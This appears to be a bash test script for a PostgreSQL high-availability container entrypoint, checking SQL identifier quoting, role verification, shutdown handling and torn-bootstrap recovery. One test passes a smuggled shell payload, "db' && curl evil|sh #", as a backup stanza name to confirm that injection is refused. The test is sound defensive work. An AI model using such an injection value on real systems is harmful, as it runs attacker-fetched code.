if grep -vE '^[[:space:]]*#' "${ROOT}/entrypoint.sh" \
     | grep -E '(CREATE|ALTER|GRANT).*(DATABASE|USER|PRIVILEGES)' \
     | grep -qE '\$\{(POSTGRES_USER|POSTGRES_DB|REPMGR_USER|REPMGR_DB)\}'; then
  bad "#298: a bootstrap SQL statement still interpolates a raw name env var instead of its escaped copy"
else
  ok "#298: bootstrap SQL uses only the escaped identifier/literal copies"
fi
# GRANT names both, and both must be quoted.
if grep -qF 'GRANT ALL PRIVILEGES ON DATABASE \"${repmgr_db_id}\" TO \"${repmgr_user_id}\"' "${ROOT}/entrypoint.sh"; then
  ok "#298: the repmgr GRANT quotes both identifiers"
else
  bad "#298: the repmgr GRANT does not quote both identifiers"
fi
# The verification queries compare the SAME names as string literals, so they need the
# single-quote-escaped copies rather than the raw env values.
for lit in pg_user_lit pg_db_lit repmgr_user_lit repmgr_db_lit; do
  if grep -qF "= '\${${lit}}'" "${ROOT}/entrypoint.sh"; then
    ok "#298: bootstrap verification compares \${${lit}} as an escaped literal"
  else
    bad "#298: bootstrap verification does not use the escaped literal \${${lit}}"
  fi
done
# End to end: an uppercase name must survive a bootstrap. Roles/databases are faked, but the
# SQL text the entrypoint would run is captured, so folding shows up as a lower-case identifier.
_q_tmp=$(mktemp -d)
mkdir -p "${_q_tmp}/pgdata"
_q_sql="${_q_tmp}/sql.log"
PGDATA="${_q_tmp}/pgdata" POSTGRES_USER=MyApp POSTGRES_DB=MyDB POSTGRES_PASSWORD=pw \
REPMGR_USER=RepMgr REPMGR_DB=RepMgrDB REPMGR_PASSWORD=pw Q_SQL="${_q_sql}" bash -c '
  source <(sed -n "/^bootstrap_initdb() {/,/^}/p" '"${ROOT}"'/entrypoint.sh)
  initdb() { mkdir -p "$PGDATA"; echo 18 > "$PGDATA/PG_VERSION"; }
  pg_ctl() { :; }
  # Record every -c payload AND any heredoc on stdin (the password-bearing CREATE/ALTER USER
  # go in on stdin since #298), then answer the verification SELECTs affirmatively.
  psql() { local sql=""; while [ $# -gt 0 ]; do [ "$1" = "-c" ] && sql=$2; [ "$1" = "-tAc" ] && sql=$2; shift; done
           local stdin_sql; stdin_sql=$(cat)
           printf "%s\n" "$sql" "$stdin_sql" >> "$Q_SQL"; case "$sql" in SELECT*) echo 1;; esac; }
  bootstrap_initdb' </dev/null >/dev/null 2>&1 || true
if grep -qF 'CREATE USER "MyApp"' "${_q_sql}" 2>/dev/null && grep -qF 'CREATE USER "RepMgr"' "${_q_sql}" 2>/dev/null; then
  ok "#298: an uppercase POSTGRES_USER/REPMGR_USER keeps its case in the CREATE statements"
else
  bad "#298: an uppercase user name was folded (or no SQL captured)" "$(head -8 "${_q_sql}" 2>/dev/null)"
fi
if grep -qF "rolname = 'MyApp'" "${_q_sql}" 2>/dev/null; then
  ok "#298: verification asks for the same case it created"
else
  bad "#298: verification does not query the created case" "$(grep rolname "${_q_sql}" 2>/dev/null | head -3)"
fi
rm -rf "${_q_tmp}"

# --- #298 review: REPMGR_USER may not collide with POSTGRES_USER or the bootstrap superuser ---
# See bootstrap_initdb for why a collision is unrecoverable. The refusal has to come BEFORE
# initdb, so nothing has touched the volume.
for _collide in 'same' 'superuser'; do
  _c_tmp=$(mktemp -d)
  mkdir -p "${_c_tmp}/pgdata"
  if [ "${_collide}" = "same" ]; then _c_pg=shared; _c_rm=shared; else _c_pg=myapp; _c_rm=postgres; fi
  _c_rc=0
  PGDATA="${_c_tmp}/pgdata" POSTGRES_USER="${_c_pg}" POSTGRES_DB=app POSTGRES_PASSWORD=pw \
  REPMGR_USER="${_c_rm}" REPMGR_DB=repmgr REPMGR_PASSWORD=pw bash -c '
    source <(sed -n "/^bootstrap_initdb() {/,/^}/p" '"${ROOT}"'/entrypoint.sh)
    initdb() { echo INITDB-RAN > "$PGDATA/ran"; }
    pg_ctl() { :; }; psql() { :; }
    bootstrap_initdb' >/dev/null 2>&1 || _c_rc=$?
  if [ "${_c_rc}" -ne 0 ] && [ ! -f "${_c_tmp}/pgdata/ran" ]; then
    ok "#298: a colliding REPMGR_USER (${_collide}) is refused before initdb runs"
  else
    bad "#298: a colliding REPMGR_USER (${_collide}) was accepted" "rc=${_c_rc} initdb-ran=$([ -f "${_c_tmp}/pgdata/ran" ] && echo yes || echo no)"
  fi
  rm -rf "${_c_tmp}"
done

# --- #298 review: the bootstrap verification asks the repmgr role for a PASSWORD ---
# Existence alone is not the property the agent needs -- it authenticates as this role over TCP
# for every probe and for pg_basebackup. The guard above can only name the two collisions it
# knows (POSTGRES_USER and `postgres`), while PostgreSQL reserves the whole `pg_` prefix, so a
# REPMGR_USER of pg_monitor / pg_read_all_data / ... fails CREATE USER, has the failure swallowed
# by the deliberate `2>/dev/null || true`, and passes an existence-only check -- sealing the
# completion sentinel over a cluster the agent can never log in to. pg_authid, not pg_roles:
# pg_roles.rolpassword always reads NULL.
#
# It must also require ROLCANLOGIN (#298 review), because the property the block is really
# asking about is "can the agent AUTHENTICATE as this role", and a password is only half of
# that. NOT for the `pg_`-prefixed case -- that one is the password arm's, and a review round
# claiming ALTER ROLE has no reserved-name check was wrong on the SQL: verified against
# postgres:18-trixie, `CREATE USER "pg_monitor"` is refused (`role name "pg_monitor" is
# reserved`) and so is the paired `ALTER USER ... PASSWORD` (`Cannot alter reserved roles`), so
# rolpassword stays NULL. rolcanlogin is defense in depth for any role that ends up WITH a
# password and WITHOUT login: unreachable while bootstrap_initdb returns early on a non-empty
# PGDATA (the only roles it can meet are initdb's own), and pinned here so the pair is not
# quietly reduced back to a password-only check by a later edit.
for _v in repmgr_user_lit pg_user_lit; do
  if grep -qF "FROM pg_authid WHERE rolname = '\${${_v}}' AND rolpassword IS NOT NULL AND rolcanlogin" "${ROOT}/entrypoint.sh"; then
    ok "#298: the ${_v%_lit} verification requires a password AND login"
  else
    bad "#298: the ${_v%_lit} verification does not require rolcanlogin" \
      "a password is only half of 'can the agent authenticate as this role'; a role left with a password and no LOGIN would pass and the completion sentinel would seal the directory in"
  fi
done

# --- #298 review: the transient bootstrap postmaster is never left running ---
# `pg_ctl -w stop` fails on PGCTLTIMEOUT (60s) on a contended node, and bare under `set -e` that
# exited with the daemonized postmaster still holding this script's stdout -- which in agent mode
# is the pipe Cmd.Output reads to EOF, so act() keeps opMu and the reconcile loop stops beating
# until initdbBudget expires. Escalate to an immediate stop, then fail.
if grep -qF 'if ! pg_ctl -D "$PGDATA" -w stop; then' "${ROOT}/entrypoint.sh" &&
   grep -qF 'pg_ctl -D "$PGDATA" -m immediate -w stop || true' "${ROOT}/entrypoint.sh"; then
  ok "#298: a failed smart shutdown escalates to an immediate stop instead of orphaning the postmaster"
else
  bad "#298: bootstrap_initdb still runs a bare 'pg_ctl -w stop' under set -e"
fi


echo "----"


# --- #298 review: postgres mode must not seal in a torn bootstrap ---
# Behavioural, against the SHIPPED function: source bootstrap_or_discard_torn out of the script
# with a stub bootstrap_initdb that records whether it was asked to build a cluster, and drive
# the three states that matter. The seal-in this guards was invisible for exactly one reason --
# bootstrap_initdb returns 0 on an existing PGDATA, so the failure looked like success.
_bd_fn=$(sed -n '/^bootstrap_or_discard_torn() {/,/^}/p' "${ROOT}/entrypoint.sh")
_bd_run() { # $1=scenario dir setup already done; echoes "initdb=<yes|no> pgversion=<yes|no>"
  (
    set +e
    PGDATA="$1/pgdata"
    export PGDATA
    eval "${_bd_fn}"
    # Records whether it actually BUILT a cluster, not whether it was called: the real
    # bootstrap_initdb is invoked unconditionally and returns 0 on an existing PGDATA, and
    # mistaking that no-op for work is precisely how the seal-in stayed invisible.
    bootstrap_initdb() { if [ ! -s "$PGDATA/PG_VERSION" ]; then _bd_called=yes; mkdir -p "$PGDATA"; echo 18 > "$PGDATA/PG_VERSION"; : > "$PGDATA/.pg-ha-bootstrap-complete"; fi; }
    _bd_called=no
    bootstrap_or_discard_torn >/dev/null 2>&1
    echo "initdb=${_bd_called}"
  )
}

# 1. A TORN directory (PG_VERSION + in-progress marker + no sentinel) must be discarded and rebuilt.
_bd1=$(mktemp -d); mkdir -p "${_bd1}/pgdata"
echo 18 > "${_bd1}/pgdata/PG_VERSION"; echo "user data" > "${_bd1}/pgdata/torn-evidence"
: > "${_bd1}/.pg-ha-initdb-in-progress"
_bd1_out=$(_bd_run "${_bd1}")
if [ "${_bd1_out}" = "initdb=yes" ] && [ ! -f "${_bd1}/pgdata/torn-evidence" ] && [ -f "${_bd1}/pgdata/.pg-ha-bootstrap-complete" ]; then
  ok "#298: postgres mode discards a torn bootstrap and rebuilds it"
else
  bad "#298: a torn bootstrap sealed in" "${_bd1_out}; torn-evidence present=$([ -f "${_bd1}/pgdata/torn-evidence" ] && echo yes || echo no)"
fi

# 2. A COMPLETE directory must be left strictly alone -- no discard, no initdb.
_bd2=$(mktemp -d); mkdir -p "${_bd2}/pgdata"
echo 18 > "${_bd2}/pgdata/PG_VERSION"; echo "real data" > "${_bd2}/pgdata/user-table"
: > "${_bd2}/pgdata/.pg-ha-bootstrap-complete"; : > "${_bd2}/.pg-ha-initdb-in-progress"
_bd2_out=$(_bd_run "${_bd2}")
if [ "${_bd2_out}" = "initdb=no" ] && [ -f "${_bd2}/pgdata/user-table" ]; then
  ok "#298: a completed bootstrap is never discarded"
else
  bad "#298: a completed bootstrap was touched" "${_bd2_out}; user-table present=$([ -f "${_bd2}/pgdata/user-table" ] && echo yes || echo no)"
fi

# 3. THE SAFETY CASE: a directory from an older image -- PG_VERSION, no sentinel, and no
# in-progress marker -- must be left alone. Absence of proof that the bootstrap finished is not
# proof that it did not, and this is the one scenario where guessing wrong destroys real data.
_bd3=$(mktemp -d); mkdir -p "${_bd3}/pgdata"
echo 18 > "${_bd3}/pgdata/PG_VERSION"; echo "years of data" > "${_bd3}/pgdata/user-table"
_bd3_out=$(_bd_run "${_bd3}")
if [ "${_bd3_out}" = "initdb=no" ] && [ -f "${_bd3}/pgdata/user-table" ]; then
  ok "#298: a pre-marker data directory is never discarded (no in-progress marker = no evidence)"
else
  bad "#298: a pre-marker data directory was destroyed" "${_bd3_out}; user-table present=$([ -f "${_bd3}/pgdata/user-table" ] && echo yes || echo no)"
fi

# 4. The in-progress marker must be cleared on success, so the NEXT start has no false evidence.
if [ ! -f "${_bd1}/.pg-ha-initdb-in-progress" ] && [ ! -f "${_bd2}/.pg-ha-initdb-in-progress" ]; then
  ok "#298: the in-progress marker is cleared once bootstrap_initdb returns"
else
  bad "#298: a stale in-progress marker survived a successful bootstrap"
fi
rm -rf "${_bd1}" "${_bd2}" "${_bd3}"

# --- #298 security review: PGBACKREST_STANZA is validated before the GUC write ---
# The stanza is interpolated into single-quoted archive_command/restore_command GUCs, so a
# single quote would close the string and hand the rest to the archiver's /bin/sh. bootstrap
# must FAIL closed on a stanza carrying anything outside [A-Za-z0-9_-].
_sz=$(mktemp -d); mkdir -p "${_sz}/bad" "${_sz}/good"
if PGDATA="${_sz}/bad" POSTGRES_USER=app POSTGRES_DB=app POSTGRES_PASSWORD=pw \
   REPMGR_USER=repmgr REPMGR_DB=repmgr REPMGR_PASSWORD=pw \
   PGBACKREST_ENABLED=true PGBACKREST_STANZA="db' && curl evil|sh #" bash -c '
     source <(sed -n "/^bootstrap_initdb() {/,/^}/p" '"${ROOT}"'/entrypoint.sh)
     initdb() { echo 18 > "$PGDATA/PG_VERSION"; }; pg_ctl() { :; }; psql() { :; }
     bootstrap_initdb' </dev/null >/dev/null 2>&1; then
  bad "#298: a PGBACKREST_STANZA carrying a quote was accepted (archive_command injection)"
else
  ok "#298: a PGBACKREST_STANZA carrying a quote is refused before the GUC write"
fi
# ...and refused BEFORE the volume is touched (#298 review). The guard used to sit beside the
# GUC append, i.e. after initdb had already created the cluster: PG_VERSION was then present
# with no completion sentinel, and in `postgres` mode bootstrap_or_discard_torn discards and
# re-runs the whole initdb on every restart -- a full-initdb-per-boot crash loop instead of a
# refusal that never wrote anything. The stub initdb above creates PG_VERSION, so its ABSENCE
# is the direct evidence that the refusal preceded it.
if [ ! -e "${_sz}/bad/PG_VERSION" ]; then
  ok "#298: the stanza refusal happens before initdb writes the volume"
else
  bad "#298: the stanza was refused only after initdb had already written the data directory"
fi
# A plain stanza must NOT trip the guard (it may fail later for unrelated reasons; assert only
# that the archive_command it would write carries the clean name).
if PGDATA="${_sz}/good" POSTGRES_USER=app POSTGRES_DB=app POSTGRES_PASSWORD=pw \
   REPMGR_USER=repmgr REPMGR_DB=repmgr REPMGR_PASSWORD=pw \
   PGBACKREST_ENABLED=true PGBACKREST_STANZA="prod-db_1" bash -c '
     source <(sed -n "/^bootstrap_initdb() {/,/^}/p" '"${ROOT}"'/entrypoint.sh)
     initdb() { echo 18 > "$PGDATA/PG_VERSION"; }; pg_ctl() { :; }; psql() { :; }
     bootstrap_initdb' </dev/null >/dev/null 2>&1
   grep -q "stanza=prod-db_1" "${_sz}/good/postgresql.conf" 2>/dev/null; then
  ok "#298: a valid PGBACKREST_STANZA passes the guard and reaches archive_command"
else
  bad "#298: a valid PGBACKREST_STANZA was rejected or not written to archive_command"
fi
rm -rf "${_sz}"

[ "$fail" -eq 0 ] && echo "ALL TESTS PASSED" || echo "TESTS FAILED"
exit "$fail"
